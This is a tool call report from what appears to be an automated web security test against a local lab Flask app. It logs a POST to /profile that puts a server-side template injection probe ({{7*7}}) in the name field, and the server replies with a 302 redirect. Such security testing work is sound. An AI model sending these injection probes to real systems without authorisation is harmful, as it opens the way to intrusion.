# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-3
- **Identifier**: profile_ssti_probe_name_field
- **Call ID**: 3ELCeuyFzX5OUm1yl8RMlVQ8niM

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ'
https: auto
method: POST
post-params: name={{7*7}}&lastname=Doe&email=john@example.com&loan_amount=10000.0&loan_term_months=60&monthly_payment=212.47
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32789/profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32789/profile)
[info] request packet (442 bytes):
POST /profile HTTP/1.1
Host: 127.0.0.1:32789
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ
Content-Type: application/x-www-form-urlencoded
Content-Length: 123

name=%7B%7B7%2A7%7D%7D&lastname=Doe&email=john%40example.com&loan_amount=10000.0&loan_term_months=60&monthly_payment=212.47
[info] remote 127.0.0.1:32789 is open
[info] dns: 171ns, connect: 224.474µs, server: 18.870543ms, total: 30.078568ms
[info] response: HTTP/1.1 302 FOUND (body size: 197)
[info] request packet [size:442] saved to /home/djx/yakit-projects/temp/http-request-2299522058.txt
[info] response packet [size:469] saved to /home/djx/yakit-projects/temp/http-response-831785536.txt
[info] response packet (469 bytes):
HTTP/1.1 302 FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 06:09:22 GMT
Content-Type: text/html; charset=utf-8
Location: /home
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Length: 197

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/home">/home</a>. If not, click the link.

``````````

## STDERR

(empty)
